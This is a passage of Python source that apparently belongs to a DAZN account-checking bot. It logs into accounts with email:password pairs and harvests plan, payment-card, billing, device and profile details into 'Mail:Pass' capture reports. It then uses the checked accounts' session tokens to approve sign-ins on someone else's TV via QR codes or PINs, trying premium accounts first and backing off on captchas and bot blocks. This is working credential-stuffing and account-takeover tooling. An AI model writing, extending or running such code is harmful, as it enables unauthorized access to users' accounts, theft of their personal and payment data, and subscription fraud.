        subs = [x for x in subscriptions if isinstance(x, dict)]
    if not subs and isinstance(subscriptions, dict) and \
            subscriptions:
        # a single subscription object (currentPlan/status/...)
        if any(k.lower() in ("currentplan", "status",
                             "nextpaymentdate", "planname")
               for k in subscriptions):
            subs = [subscriptions]
    subs = [x for x in subs if isinstance(x, dict)]
    cap["subscriptions_count"] = len(subs) or None
    sub = subs[0] if subs else {}
    if subs:
        lines = []
        for x in subs[:6]:
            nm = _scalar(_find(x, ("planName", "tierName",
                                   "productName", "name", "plan",
                                   "currentPlan")))
            st = _scalar(_find(x, ("status", "subscriptionStatus",
                                   "state")))
            ex = _fmt_date(_find(x, ("nextPaymentDate",
                                     "nextBillingDate",
                                     "renewalDate", "expiryDate",
                                     "endDate", "expiresAt")))
            lines.append(" / ".join(str(v) for v in (nm, st, ex)
                                    if v not in (None, "")))
        cap["all_subscriptions"] = "; ".join(
            x for x in lines if x) or None
    else:
        cap["all_subscriptions"] = None

    plan = spick(sub, "planName", "tierName", "productName",
                 "packageName", "membershipName", "plan", "tier",
                 "currentPlan", "name")
    cap["plan"] = _scalar(plan)
    cap["plan_id"] = _scalar(spick(
        sub, "planId", "tierId", "productId", "sku", "offerId",
        "entitlementSetId"))
    if not cap["plan_id"] and isinstance(plan, dict):
        cap["plan_id"] = _scalar(_find(plan, ("id", "sku", "code")))
    cap["plan_period"] = _scalar(spick(
        sub, "period", "billingPeriod", "planType", "interval",
        "billingCycle", "term"))
    cap["subscription_status"] = _scalar(spick(
        sub, "status", "subscriptionStatus", "state",
        "membershipStatus"))
    cap["membership"] = _scalar(spick(
        sub, "membership", "membershipType", "subscriptionType",
        "accountType"))
    cap["start_date"] = _fmt_date(spick(
        sub, "startDate", "subscriptionStart", "activatedAt",
        "currentPeriodStart", "validFrom"))
    cap["next_payment_date"] = _fmt_date(spick(
        sub, "nextPaymentDate", "nextBillingDate", "renewalDate",
        "nextChargeDate"))
    cap["expiry"] = _fmt_date(spick(
        sub, "expiryDate", "endDate", "currentPeriodEnd",
        "validUntil", "expiresAt", "expirationDate")) or \
        cap["next_payment_date"]
    cap["days_left"] = _days_left(cap["expiry"])
    cap["auto_renew"] = _as_bool(spick(
        sub, "autoRenew", "isAutoRenew", "renewalEnabled",
        "autoRenewal"))
    cap["trial"] = _as_bool(spick(
        sub, "isTrial", "inTrial", "freeTrial", "trialActive"))
    cap["trial_end"] = _fmt_date(spick(
        sub, "trialEndDate", "trialEnd", "trialExpiresAt"))
    cap["cancelled"] = _as_bool(spick(
        sub, "cancelled", "isCancelled", "cancellationPending",
        "cancelAtPeriodEnd"))
    if str(cap["subscription_status"] or "").lower() in (
            "cancelled", "canceled", "cancel_pending"):
        cap["cancelled"] = True
    if cap["cancelled"] is None:
        cap["cancelled"] = _as_bool(ppick("AccountCancelled"))
    cap["cancellation_date"] = _fmt_date(spick(
        sub, "cancellationDate", "cancelledAt", "cancelDate",
        "effectiveCancellationDate"))
    cap["paused"] = _as_bool(spick(
        sub, "paused", "isPaused", "pauseUntil"))
    if cap["paused"] is None:
        cap["paused"] = _as_bool(ppick("PauseScheduled"))
    cap["grace_period"] = _as_bool(spick(
        sub, "inGracePeriod", "gracePeriod", "paymentGrace"))
    if not cap["currency"]:
        cap["currency"] = _scalar(spick(
            sub, "currency", "currencyCode")) or _scalar(paypick(
            sub, "currency", "currencyCode"))
    price = spick(sub, "price", "amount", "billingAmount",
                  "nextPaymentAmount", "recurringAmount")
    if isinstance(price, dict):
        cap["currency"] = cap["currency"] or _scalar(
            _find(price, ("currency", "currencyCode")))
        price = _find(price, ("value", "amount", "price"))
    cap["price"] = ("%s %s" % (price, cap["currency"] or "")
                    ).strip() if price not in (None, "") else None
    cap["next_payment_amount"] = _scalar(spick(
        sub, "nextPaymentAmount", "nextChargeAmount",
        "upcomingAmount"))
    if cap["next_payment_amount"] not in (None, "") and \
            cap["currency"]:
        cap["next_payment_amount"] = "%s %s" % (
            cap["next_payment_amount"], cap["currency"])
    cap["entitlements"] = _scalar(spick(
        sub, "entitlements", "entitlement", "features",
        "includedContent", "contentAccess"))
    cap["concurrent_streams"] = _scalar(spick(
        sub, "concurrentStreams", "maxConcurrentStreams",
        "simultaneousStreams", "streamLimit"))
    cap["device_limit"] = _scalar(spick(
        sub, "deviceLimit", "maxDevices", "registeredDeviceLimit",
        "maxRegisteredDevices"))
    cap["extra_location"] = _as_bool(spick(
        sub, "extraLocation", "hasExtraLocation",
        "extraLocationActive"))
    cap["eu_portability"] = _as_bool(spick(
        sub, "euPortability", "portability", "portable"))
    if cap["eu_portability"] is None:
        cap["eu_portability"] = _as_bool(ppick("ContentPortability"))

    # ---- payment
    pay = paypick(sub, "paymentMethod", "paymentType",
                "billingMethod", "cardBrand", "brand")
    pay_obj = pay if isinstance(pay, dict) else {}
    brand = _scalar(_find(pay_obj, ("brand", "cardBrand", "scheme",
                                    "network"))) or (
        _scalar(pay) if not pay_obj else None)
    pay_type = _scalar(_find(pay_obj, ("type", "methodType",
                                       "kind"))) or _scalar(paypick(
        sub, "paymentMethodType", "methodType"))
    last4 = _find(pay_obj, ("last4", "lastFour", "lastFourDigits",
                            "maskedCardNumber", "cardNumber",
                            "maskedNumber")) or paypick(
        sub, "last4", "cardLast4", "maskedCardNumber")
    pay_email = _find(pay_obj, ("email", "payerEmail",
                                "paypalEmail", "accountEmail"))
    cap["payment_brand"] = brand
    cap["payment_type"] = pay_type
    cap["payment_last4"] = (_mask_payment(last4)
                            if last4 not in (None, "") else None)
    cap["payment_account"] = _mask_email(pay_email) \
        if pay_email else None
    exp_m = _find(pay_obj, ("expiryMonth", "expMonth", "month"))
    exp_y = _find(pay_obj, ("expiryYear", "expYear", "year"))
    expiry = _find(pay_obj, ("expiry", "expiryDate",
                             "expirationDate", "cardExpiry")) or \
        paypick(sub, "cardExpiry", "paymentExpiry")
    if exp_m and exp_y:
        cap["payment_expiry"] = "%02d/%s" % (int(exp_m), exp_y) \
            if str(exp_m).isdigit() else "%s/%s" % (exp_m, exp_y)
    elif expiry:
        m = re.search(r"(\d{4})-(\d{2})", str(expiry))
        cap["payment_expiry"] = ("%s/%s" % (m.group(2), m.group(1))
                                 if m else str(expiry))
    else:
        cap["payment_expiry"] = None
    cap["payment_method"] = " ".join(str(x) for x in (
        brand, pay_type if pay_type != brand else None,
        cap["payment_last4"], cap["payment_account"]) if x) or None
    cap["billed_via"] = _scalar(paypick(
        sub, "billingProvider", "paymentProvider", "store",
        "billedVia", "purchasePlatform"))
    if not cap["billed_via"] and str(brand or "").lower() in (
            "paypal", "apple", "google", "itunes", "google play"):
        cap["billed_via"] = brand
    history = _find_list(src, ("paymentHistory", "payments",
                               "transactions", "billingHistory",
                               "invoices")) or _extra_list(
        extra, ("date", "paymentDate", "amount", "status"))
    cap["payments_count"] = len(history) or None
    if history and isinstance(history[0], dict):
        h = history[0]
        cap["last_payment_date"] = _fmt_date(_find(
            h, ("date", "paymentDate", "chargedAt", "createdAt",
                "transactionDate")))
        amt = _find(h, ("amount", "price", "total"))
        if isinstance(amt, dict):
            amt = _find(amt, ("value", "amount"))
        cap["last_payment_amount"] = (
            "%s %s" % (amt, cap["currency"] or "")).strip() \
            if amt not in (None, "") else None
        cap["last_payment_status"] = _scalar(_find(
            h, ("status", "state", "result")))
    else:
        cap["last_payment_date"] = _fmt_date(paypick(
            sub, "lastPaymentDate", "lastChargedAt",
            "previousPaymentDate"))
        cap["last_payment_amount"] = _scalar(paypick(
            sub, "lastPaymentAmount", "lastChargeAmount"))
        cap["last_payment_status"] = _scalar(paypick(
            sub, "lastPaymentStatus"))

    # ---- PPV / purchases / profiles / devices / sessions
    purchases = _find_list(src, ("ppvPurchases", "purchases",
                                 "payPerView", "events",
                                 "purchasedEvents", "orders"))
    cap["ppv_count"] = len(purchases) or None
    if purchases:
        names = []
        for p in purchases[:6]:
            if isinstance(p, dict):
                nm = _scalar(_find(p, ("name", "title",
                                       "eventName", "productName")))
                dt = _fmt_date(_find(p, ("purchaseDate", "date",
                                         "purchasedAt")))
                names.append(" ".join(str(x) for x in (nm, dt)
                                      if x))
            else:
                names.append(str(p))
        cap["ppv_purchases"] = "; ".join(x for x in names if x) \
            or None
    else:
        cap["ppv_purchases"] = None
    profiles = _find_list(src, ("profiles", "userProfiles",
                                "viewerProfiles"))
    cap["profiles_count"] = len(profiles) or None
    if profiles:
        names = []
        for pr in profiles:
            if isinstance(pr, dict):
                nm = _scalar(_find(pr, ("name", "displayName",
                                        "profileName")))
                if nm:
                    names.append(str(nm))
            elif pr:
                names.append(str(pr))
        cap["profiles"] = ", ".join(names) or None
    else:
        cap["profiles"] = None
    devices = _find_list(src, ("devices", "registeredDevices",
                               "connectedDevices", "sessions",
                               "activeSessions")) or _extra_list(
        extra, ("deviceType", "deviceName", "platform",
                "lastActive", "model"))
    cap["devices_count"] = len(devices) or None
    if devices:
        lines = []
        for d in devices[:8]:
            if isinstance(d, dict):
                bits = [_scalar(_find(d, ("deviceType", "type",
                                          "category"))),
                        _scalar(_find(d, ("name", "deviceName",
                                          "model", "brand"))),
                        _scalar(_find(d, ("platform", "os",
                                          "operatingSystem"))),
                        _scalar(_find(d, ("browser", "app",
                                          "client"))),
                        _scalar(_find(d, ("country", "location",
                                          "countryCode"))),
                        _fmt_date(_find(d, ("lastActive",
                                            "lastSeen",
                                            "lastUsedAt",
                                            "activeAt")))]
                lines.append(" / ".join(str(x) for x in bits if x)
                             or "device")
            else:
                lines.append(str(d))
        cap["devices"] = "%d (%s)" % (len(devices),
                                      "; ".join(lines))
        cap["devices_list"] = "; ".join(lines)
    else:
        dc = pick("deviceCount", "registeredDeviceCount")
        cap["devices"] = str(dc) if dc not in (None, "") else None
        cap["devices_list"] = None
        cap["devices_count"] = dc if isinstance(dc, int) else None

    status = str(cap["subscription_status"] or "").lower()
    cap["plan_active"] = bool(
        status in ("active", "subscribed", "trial", "trialing",
                   "paid", "current")
        or (cap["days_left"] is not None and cap["days_left"] >= 0
            and cap["plan"]))
    cap["is_premium"] = bool(cap["plan_active"] and cap["plan"]
                             and "free" not in str(
                                 cap["plan"]).lower())
    # Subscriptions 404 / empty list = "Subscription not found
    # for user" = a Free account, NOT unknown (40/45 live hits
    # were 404 and rendered Membership/Plan/Status as —).
    no_sub = subscription_state == "not_found" or (
        subscription_state == "ok" and not subs)
    if no_sub and not cap["is_premium"]:
        cap["membership"] = "Free"
        cap["plan"] = cap["plan"] or "Free"
        cap["subscription_status"] = (
            cap["subscription_status"] or "No subscription")
        cap["subscriptions_count"] = 0
        cap["plan_active"] = False
        cap["is_premium"] = False
    cap["membership"] = cap["membership"] or (
        "Premium" if cap["is_premium"] else
        "Free" if cap["plan"] or subs else None)
    return cap


def check_dazn_account(email, password, session=None):
    """Login + full capture. {alive, verdict, detail, capture, token}.

    ``alive`` means the login succeeded. Capture endpoints are
    best-effort: a failed profile/subscription fetch is reported
    in capture['live_check'], never faked.
    """
    s = session or _session()
    login = login_dazn(email, password, session=s)
    if not login["ok"]:
        return {"alive": False, "verdict": login["verdict"],
                "detail": login["detail"],
                "capture": {"email": email}, "token": ""}
    token = login["token"]
    headers = {"Authorization": "Bearer %s" % token,
               "Origin": "https://www.dazn.com"}
    profile, subscriptions, extras, notes = {}, {}, [], []
    sub_state = None
    endpoints = (("profile", PROFILE_URL),
                 ("subscriptions", SUBSCRIPTIONS_URL),
                 ("payment-method", PAYMENT_METHODS_URL),
                 ("payment-history", PAYMENT_HISTORY_URL),
                 ("devices", DEVICES_URL),
                 ("user", USER_DETAILS_URL),
                 ("entitlements", ENTITLEMENTS_URL))
    for label, url in endpoints:
        try:
            r = _request(s, "get", url, headers=headers)
            if label == "subscriptions" and r.status_code == 404:
                # v1 fallback before declaring no subscription
                r = _request(s, "get", SUBSCRIPTIONS_V1_URL,
                             headers=headers)
                if r.status_code == 200:
                    notes.append("subscriptions v1 ok")
            if r.status_code == 200:
                body = _json(r)
                if label == "profile":
                    profile = body
                elif label == "subscriptions":
                    subscriptions = body
                    sub_state = "ok"
                else:
                    extras.append(body)
                if not (label == "subscriptions"
                        and notes and notes[-1].endswith("v1 ok")):
                    notes.append("%s ok" % label)
                # shape keys only (no values) so a live sample
                # maps exactly what DAZN returned
                if label in ("profile", "subscriptions") and \
                        isinstance(body, dict) and body:
                    notes.append("%s keys: %s" % (
                        label, ",".join(sorted(
                            str(k) for k in body)[:14])))
                elif label == "subscriptions" and \
                        isinstance(body, list):
                    notes.append("subscriptions list[%d]" % len(body))
            else:
                notes.append("%s HTTP %d" % (label, r.status_code))
                if label == "subscriptions" and \
                        r.status_code == 404:
                    sub_state = "not_found"
        except Exception as exc:
            notes.append("%s %s" % (label, type(exc).__name__))
    cap = dazn_capture(email, login["identity"], profile,
                       subscriptions, *extras,
                       subscription_state=sub_state)
    cap["live_check"] = "; ".join(notes)
    return {"alive": True, "verdict": "success", "detail": "",
            "capture": cap, "token": token,
            "mailpass": "%s:%s" % (email, password)}


# --------------------------------------------------------------------- TV
def decode_qr_image(data):
    """Decode a QR code from image bytes -> text or None.

    zxing-cpp + Pillow; tries original, grayscale, upscale and
    rotations so a photo of a TV screen decodes. The decoded
    text is a credential (device token) — callers must never
    echo/log it; only host/path/param names may be reported.
    """
    try:
        import io as _io
        import zxingcpp
        from PIL import Image
        img = Image.open(_io.BytesIO(data))
        img.load()
    except Exception:
        return None
    variants = [img, img.convert("L")]
    try:
        w, h = img.size
        if max(w, h) < 1600:
            variants.append(img.convert("L").resize(
                (w * 2, h * 2)))
        for angle in (90, 180, 270):
            variants.append(img.convert("L").rotate(angle,
                                                     expand=True))
    except Exception:
        pass
    for variant in variants:
        try:
            for result in zxingcpp.read_barcodes(variant):
                text = (result.text or "").strip()
                if text:
                    return text
        except Exception:
            continue
    return None


_DEVICE_PATH_RE = re.compile(
    r"/(?:[a-z]{2}(?:-[a-z]{2})?/)?signin/device/"
    r"([A-Za-z0-9][A-Za-z0-9\-_]{15,63})/?$", re.I)
_DEVICE_PARAM_KEYS = ("secondscreenid", "secondscreenidentifier")


def _extract_second_screen_id(code):
    """Second-screen id from a device QR link, or None.

    INTERNAL ONLY: the id is a credential — callers must
    never return, log or echo it (parse_dazn_tv_input stays
    redacted; only the approval POST uses the value).
    """
    raw = str(code or "").strip()
    m = re.search(r"https?://[^\s]+", raw, re.I)
    if not m:
        return None
    parts = urllib.parse.urlsplit(m.group(0).rstrip(").,]"))
    hit = _DEVICE_PATH_RE.search(parts.path or "")
    if hit:
        return hit.group(1)
    for k, v in (urllib.parse.parse_qsl(parts.query)
                 + urllib.parse.parse_qsl(parts.fragment)):
        if k.lower() in _DEVICE_PARAM_KEYS and re.fullmatch(
                r"[A-Za-z0-9][A-Za-z0-9\-_]{15,63}",
                (v or "").strip()):
            return v.strip()
    return None


def parse_dazn_tv_input(code):
    """Parse a TV QR link / bare code.

    Returns {kind: pin|device|link|code|invalid, pin,
    param_names, host, path}. Parameter VALUES other than a
    6-digit PIN are never returned/echoed (a QR token is a
    credential); the device id is extracted separately by
    _extract_second_screen_id for the approval call only.
    """
    raw = str(code or "").strip()
    if not raw:
        return {"kind": "invalid", "pin": None, "param_names": [],
                "host": "", "path": ""}
    m = re.search(r"https?://[^\s]+", raw, re.I)
    if m:
        url = m.group(0).rstrip(").,]")
        parts = urllib.parse.urlsplit(url)
        params = urllib.parse.parse_qsl(parts.query,
                                        keep_blank_values=True)
        frag = urllib.parse.parse_qsl(parts.fragment,
                                      keep_blank_values=True)
        all_params = params + frag
        names = [k for k, _v in all_params]
        pin = None
        for k, v in all_params:
            if k.lower() in _TV_PARAM_KEYS and re.fullmatch(
                    r"\d{6}", (v or "").strip()):
                pin = v.strip()
                break
        if pin is None:
            seg = [s for s in parts.path.split("/") if s]
            for s in seg:
                if re.fullmatch(r"\d{6}", s):
                    pin = s
                    break
        # Consumer QR: /signin/device/<secondScreenId>
        # (learned 2026-12-13; optional locale prefix, or a
        # secondScreenId query param). The id value is never
        # returned here — path stays redacted.
        if _extract_second_screen_id(url):
            return {"kind": "device", "pin": None,
                    "param_names": names,
                    "host": parts.netloc.lower(),
                    "path": "/signin/device/<token>"}
        safe_path = re.sub(r"/[0-9a-fA-F]{16,64}(?=/|$)",
                           "/<token>", parts.path)
        return {"kind": "pin" if pin else "link", "pin": pin,
                "param_names": names, "host": parts.netloc.lower(),
                "path": safe_path}
    compact = re.sub(r"[\s\-]+", "", raw).upper()
    if re.fullmatch(r"\d{6}", compact):
        return {"kind": "pin", "pin": compact, "param_names": [],
                "host": "", "path": ""}
    if 4 <= len(compact) <= 12 and compact.isalnum():
        return {"kind": "code", "pin": None, "param_names": [],
                "host": "", "path": ""}
    return {"kind": "invalid", "pin": None, "param_names": [],
            "host": "", "path": ""}


def _account_strength(acc):
    cap = (acc or {}).get("capture") or {}
    return (1 if cap.get("is_premium") else 0,
            1 if cap.get("plan_active") else 0,
            cap.get("days_left") or 0)


def _classify_tv_response(status, body_text):
    text = (body_text or "").lower()
    if status in (200, 201, 204):
        return "success", "DAZN accepted the TV pairing PIN"
    if "pinnotfound" in text or "pin isn't recognised" in text \
            or "pin not found" in text or "invalid pin" in text \
            or "invalid code" in text or "expired pin" in text:
        return "invalid_code", ("DAZN did not recognise that TV "
                                "PIN (wrong or expired) — generate "
                                "a fresh code on the TV")
    if status == 401 or "sessionexpired" in text \
            or "session expired" in text or "signinagain" in text:
        return "session_expired", ("DAZN session expired — check "
                                   "the account again with /dazn, "
                                   "then retry the TV code")
    verdict, detail = classify_error(status, body_text)
    if verdict == "login_rejected":
        verdict = "invalid_code"
        detail = ("DAZN rejected the TV pairing (HTTP %s) — "
                  "wrong/expired code or wrong account type"
                  % status)
    return verdict, detail


def _second_screen_device_token_url(s):
    """Resolve SecondScreenDeviceToken v1 like the web app.

    Reads the anonymous startup service dictionary; falls
    back to the proven URL on any failure. Cached 1 hour.
    Only an https *.indazn.com URL is ever accepted.
    """
    now = time.time()
    cached = _second_screen_url_cache
    if cached["url"] and now - cached["at"] < 3600:
        return cached["url"]
    url = SECOND_SCREEN_DEVICE_TOKEN_URL
    try:
        r = _request(s, "get", STARTUP_MAIN_URL)
        if r.status_code == 200:
            path = (((_json(r).get("ServiceDictionary") or {})
                     .get("SecondScreenDeviceToken") or {})
                    .get("Versions") or {}).get("v1", {}) \
                .get("ServicePath") or ""
            parts = urllib.parse.urlsplit(path)
            if parts.scheme == "https" and (
                    parts.netloc.lower().endswith(".indazn.com")):
                url = path
    except Exception:
        pass
    cached["url"], cached["at"] = url, now
    return url


def _classify_device_response(status, body_text):
    """(verdict, detail) for a second-screen approval POST."""
    text = (body_text or "").lower()
    error_body = any(k in text for k in (
        "odata.error", "missing_jwt", "oem_details_not_found",
        "not_found", "not found", "expired", "invalid"))
    if status in (200, 201, 204) and not error_body:
        return "success", ("DAZN accepted the TV device "
                           "sign-in — the TV should sign in "
                           "by itself now")
    if "missing_jwt" in text or status == 401 or any(
            k in text for k in ("unauthorized", "unauthenticated",
                                "sessionexpired", "session expired",
                                "invalid token", "jwt")):
        return "session_expired", (
            "DAZN did not accept the checked account's session "
            "for TV approval (HTTP %s) — check the account "
            "again with /dazn, then send a fresh TV QR" % status)
    if status == 404 or "oem_details_not_found" in text or \
            "not_found" in text or "not found" in text or \
            "expired" in text:
        return "invalid_code", (
            "DAZN did not recognise that TV QR (wrong or "
            "expired) — generate a fresh QR on the TV and "
            "send it again quickly")
    verdict, detail = classify_error(status, body_text)
    if verdict in ("login_rejected", "wrong_password"):
        verdict = "invalid_code"
        detail = ("DAZN rejected the TV device approval "
                  "(HTTP %s) — the QR may be expired or the "
                  "account type cannot pair this TV" % status)
    return verdict, detail


def _approve_device_link(second_id, accounts, base, s,
                         progress_cb=None):
    """POST secondScreenId with each checked account's token.

    Mirrors DAZN's DevicePairing page: optional OEM-details
    lookup first (validates the QR, names the TV platform),
    then POST {"secondScreenId": id} with Authorization:
    Bearer <account auth token>. Strongest first, max
    MAX_ACCOUNTS_PER_CODE, stops on success / invalid QR /
    rate-limit / bot-block / captcha. The id is never
    returned or echoed.
    """
    # OEM details (best-effort): a definitive 404 means the
    # QR is dead — do not burn account attempts on it.
    first_token = ""
    for acc in accounts:
        if (acc or {}).get("token"):
            first_token = acc["token"]
            break
    try:
        r = _request(
            s, "get",
            SECOND_SCREEN_OEM_DETAILS_URL + "/" + second_id,
            headers={"Authorization": "Bearer %s" % first_token}
            if first_token else {})
        if r.status_code == 404 and \
                "oem_details_not_found" in (r.text or "").lower():
            return dict(base, verdict="invalid_code",
                        last_detail=(
                            "DAZN did not recognise that TV QR "
                            "(expired) — generate a fresh QR on "
                            "the TV and send it again quickly. "
                            "Fallback: scan the fresh QR with "
                            "your phone while signed in to the "
                            "checked account."))
        if r.status_code == 200:
            body = _json(r)
            platform = _find(body, ("platform",))
            manufacture = _find(body, ("manufacture",
                                       "manufacturer"))
            device = {}
            if isinstance(platform, str) and platform:
                device["platform"] = platform[:60]
            if isinstance(manufacture, str) and manufacture:
                device["manufacture"] = manufacture[:60]
            if device:
                base = dict(base, device=device)
    except Exception:
        pass  # approval POST below is the real verdict
    url = _second_screen_device_token_url(s)
    last_verdict, last_detail = "failed", ""
    for i, acc in enumerate(accounts[:MAX_ACCOUNTS_PER_CODE], 1):
        if progress_cb:
            progress_cb(i, min(len(accounts),
                               MAX_ACCOUNTS_PER_CODE), "DAZN TV")
        token = (acc or {}).get("token") or ""
        if not token:
            last_verdict = "session_expired"
            last_detail = ("Loaded account has no auth token — "
                           "check it again with /dazn first.")
            continue
        base["tried"] += 1
        try:
            r = _request(
                s, "post", url,
                json={"secondScreenId": second_id},
                headers={"Authorization": "Bearer %s" % token,
                         "Cache-Control": "no-cache"})
        except Exception as exc:
            last_verdict = ("network_timeout" if _is_timeout(exc)
                            else "network")
            last_detail = ("Network error approving the TV QR "
                           "(%s) — approval was NOT confirmed; "
                           "retry once with a fresh TV QR."
                           % type(exc).__name__)
            break
        verdict, detail = _classify_device_response(
            r.status_code, r.text or "")
        if verdict == "success":
            return dict(base, ok=True, verdict="success",
                        account=acc, last_detail=detail)
        last_verdict, last_detail = verdict, detail
        if verdict in ("rate_limited", "bot_blocked", "captcha",
                       "invalid_code"):
            break  # same QR will not fix itself on next account
    if last_detail:
        last_detail += (" Fallback: scan the TV QR with your "
                        "phone while signed in to the checked "
                        "account and the TV signs in by itself.")
    return dict(base, verdict=last_verdict,
                last_detail=last_detail)


def try_dazn_tv_login(code, accounts, progress_cb=None, session=None):
    """Approve DAZN TV sign-in with loaded accounts.

    Two proven paths, strongest account first (premium,
    active, most days left), max MAX_ACCOUNTS_PER_CODE
    attempts, stops on success, rate-limit, bot-block or
    captcha; success only on an explicit approval response:
      - consumer QR link /signin/device/<secondScreenId>:
        POST second-screen subscribed/ {"secondScreenId"}
        with the account's Bearer token (DAZN's own
        DevicePairing flow);
      - 6-digit PIN: POST pinactivation {"pin"}.
    Other links return tv_not_proven (format unmapped).
    """
    accounts = sorted(list(accounts or []),
                      key=_account_strength, reverse=True)
    parsed = parse_dazn_tv_input(code)
    base = {"ok": False, "account": None, "tried": 0,
            "total": len(accounts), "parsed": {
                "kind": parsed["kind"],
                "param_names": parsed["param_names"],
                "host": parsed["host"], "path": parsed["path"]}}
    if not accounts:
        return dict(base, verdict="no_accounts",
                    last_detail="No DAZN account loaded — send "
                                "/dazn and check an account first.")
    if parsed["kind"] == "device":
        second_id = _extract_second_screen_id(code)
        if not second_id:
            return dict(base, verdict="tv_not_proven",
                        last_detail=(
                            "QR decoded as a DAZN device link "
                            "but no second-screen id could be "
                            "read from it — send a clearer QR "
                            "photo, or scan it with your phone "
                            "while signed in to the checked "
                            "account."))
        return _approve_device_link(
            second_id, accounts, base, session or _session(),
            progress_cb=progress_cb)
    if parsed["kind"] != "pin":
        names = (", ".join(parsed["param_names"])
                 if parsed["param_names"] else "none")
        return dict(base, verdict="tv_not_proven", last_detail=(
            "DAZN TV activation needs the 6-digit PIN shown on "
            "the TV (Pin and pair). What you sent has no 6-digit "
            "PIN (link parameters seen: %s). On the TV open DAZN "
            "→ Log in: if it shows a 6-digit code, send that code; "
            "if it only shows a QR, send the FULL QR link exactly "
            "as scanned so its format can be mapped — or scan it "
            "with your phone (dazn.com/signin) and sign in with "
            "the checked account; the TV signs in by itself."
            % names))
    s = session or _session()
    last_verdict, last_detail = "failed", ""
    for i, acc in enumerate(accounts[:MAX_ACCOUNTS_PER_CODE], 1):
        if progress_cb:
            progress_cb(i, min(len(accounts),
                               MAX_ACCOUNTS_PER_CODE), "DAZN TV")
        token = (acc or {}).get("token") or ""
        if not token:
            last_verdict = "session_expired"
            last_detail = ("Loaded account has no auth token — "
                           "check it again with /dazn first.")
            continue
        base["tried"] += 1
        try:
            r = _request(s, "post", PINACTIVATION_URL,
                         json={"pin": parsed["pin"]},
                         headers={"Authorization":
                                  "Bearer %s" % token})
        except Exception as exc:
            last_verdict = ("network_timeout" if _is_timeout(exc)
                            else "network")
            last_detail = ("Network error approving the TV PIN "
                           "(%s) — the code was NOT confirmed; "
                           "retry once with a fresh TV code."
                           % type(exc).__name__)
            break
        verdict, detail = _classify_tv_response(
            r.status_code, r.text or "")
        if verdict == "success":
            return dict(base, ok=True, verdict="success",
                        account=acc, last_detail=detail)
        last_verdict, last_detail = verdict, detail
        if verdict in ("rate_limited", "bot_blocked", "captcha",
                       "invalid_code"):
            break  # same PIN will not fix itself on next account
    return dict(base, verdict=last_verdict, last_detail=last_detail)


# ----------------------------------------------------------------- format
CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan ID / tier", "plan_id"), ("Plan period", "plan_period"),
    ("Status", "subscription_status"), ("Premium", "is_premium"),
    ("Plan active", "plan_active"),
    ("Subscription start", "start_date"),
    ("Expiry", "expiry"), ("Next payment date", "next_payment_date"),
    ("Next payment amount", "next_payment_amount"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("Trial", "trial"), ("Trial ends", "trial_end"),
    ("Cancelled", "cancelled"),
    ("Cancellation date", "cancellation_date"),
    ("Paused", "paused"), ("Grace period", "grace_period"),
    ("Price", "price"), ("Currency", "currency"),
    ("Entitlements", "entitlements"),
    ("Concurrent streams", "concurrent_streams"),
    ("Device limit", "device_limit"),
    ("Extra Location", "extra_location"),
    ("EU portability", "eu_portability"),
    ("Subscriptions", "subscriptions_count"),
    ("All subscriptions", "all_subscriptions"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment type", "payment_type"),
    ("Payment last4", "payment_last4"),
    ("Payment account", "payment_account"),
    ("Payment expiry", "payment_expiry"),
    ("Billed via", "billed_via"),
    ("Payments / invoices", "payments_count"),
    ("Last payment date", "last_payment_date"),
    ("Last payment amount", "last_payment_amount"),
    ("Last payment status", "last_payment_status"),
    ("PPV purchases", "ppv_count"),
    ("PPV list", "ppv_purchases"),
    ("Name", "name"), ("First name", "first_name"),
    ("Last name", "last_name"), ("Username", "username"),
    ("Email", "email_masked"), ("Email verified", "email_verified"),
    ("Phone", "phone"), ("Phone verified", "phone_verified"),
    ("Date of birth (year)", "dob_year"), ("Age", "age"),
    ("Age/identity verified", "age_verified"),
    ("Gender", "gender"), ("Country", "country"),
    ("Home location", "home_location"),
    ("Address area", "address_area"),
    ("Language", "language"), ("Timezone", "timezone"),
    ("Member since", "created"), ("Last login", "last_login"),
    ("Account status", "account_status"),
    ("Suspended/blocked", "suspended"),
    ("2FA enabled", "two_factor"),
    ("Login provider", "login_provider"),
    ("Parental PIN set", "parental_pin"),
    ("Marketing emails", "marketing_emails"),
    ("Favourite teams", "favourite_teams"),
    ("Favourite sports", "favourite_sports"),
    ("Profiles", "profiles_count"), ("Profile names", "profiles"),
    ("Devices", "devices"), ("Devices count", "devices_count"),
    ("Devices list", "devices_list"),
    ("Account ID", "account_id"), ("Live check", "live_check"),
    ("Checked at", "checked_at"),
]


_FREE_NA_KEYS = {
    "plan_id", "plan_period", "start_date", "expiry",
    "next_payment_date", "next_payment_amount", "days_left",
    "auto_renew", "trial", "trial_end", "cancelled",
    "cancellation_date", "paused", "grace_period", "price",
    "entitlements", "concurrent_streams", "device_limit",
    "extra_location", "eu_portability", "all_subscriptions",
    "payment_method", "payment_brand", "payment_type",
    "payment_last4", "payment_account", "payment_expiry",
    "billed_via", "payments_count", "last_payment_date",
    "last_payment_amount", "last_payment_status", "ppv_count",
    "ppv_purchases"}


def _row_value(cap, key):
    value = (cap or {}).get(key)
    if value is None or value == "":
        if (cap or {}).get("membership") == "Free" and \
                key in _FREE_NA_KEYS:
            return None
        return None
    if isinstance(value, bool):
        return "Yes" if value else "No"
    return value


def capture_lines(cap):
    cap = cap or {}
    return "\n".join("  • %s: %s" % (label, uiformat.safe(
        _row_value(cap, key))) for label, key in CAPTURE_ROWS
        if _row_value(cap, key) is not None)


def plain_capture(cap, mailpass=None):
    cap = cap or {}
    lines = []
    if mailpass:
        lines.append("Mail:Pass: %s" % mailpass)
    lines += ["%s: %s" % (label, _row_value(cap, key))
              for label, key in CAPTURE_ROWS
              if _row_value(cap, key) is not None]
    return "\n".join(lines)


_CARD_GROUPS = [
    ("Plan", "crown", "👑", (
        "membership", "plan", "plan_id", "plan_period",
        "subscription_status", "is_premium", "plan_active",
        "start_date", "expiry", "next_payment_date",
        "next_payment_amount", "days_left", "auto_renew", "trial",
        "trial_end", "cancelled", "cancellation_date", "paused",
        "grace_period", "price", "currency", "entitlements",
        "concurrent_streams", "device_limit", "extra_location",
        "eu_portability", "subscriptions_count",
        "all_subscriptions")),
    ("Payment", "card", "💳", (
        "payment_method", "payment_brand", "payment_type",
        "payment_last4", "payment_account", "payment_expiry",
        "billed_via", "payments_count", "last_payment_date",
